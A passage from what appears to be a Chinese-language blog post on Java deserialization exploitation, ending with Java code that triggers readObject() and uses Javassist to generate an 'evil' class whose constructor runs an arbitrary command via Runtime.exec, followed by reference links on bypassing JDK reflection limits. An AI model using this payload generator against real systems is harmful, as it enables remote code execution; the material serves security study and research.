        objectInputStream.readObject();
    }

    //一个短的命令执行class，用javassist写的
    public static byte[] getshortclass(String cmd) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass clazz = pool.makeClass("evil");
//        CtClass superClass = pool.get(AbstractTranslet.class.getName());
//        clazz.setSuperclass(superClass);
        CtConstructor constructor = new CtConstructor(new CtClass[]{}, clazz);
        constructor.setBody("Runtime.getRuntime().exec(\""+cmd+"\");");
        clazz.addConstructor(constructor);
        byte[] bytes = clazz.toBytecode();
        return bytes;
    }
}
```

![](./images/15.webp)

参考文章：<https://h3rmesk1t.github.io/2024/10/23/Unsafe%E7%BB%95%E8%BF%87%E9%AB%98%E7%89%88%E6%9C%ACJDK%E5%8F%8D%E5%B0%84%E9%99%90%E5%88%B6/>

<https://github.com/un1novvn/Java-unser-utils-17/>

<https://www.cnblogs.com/Chary/articles/19487520>
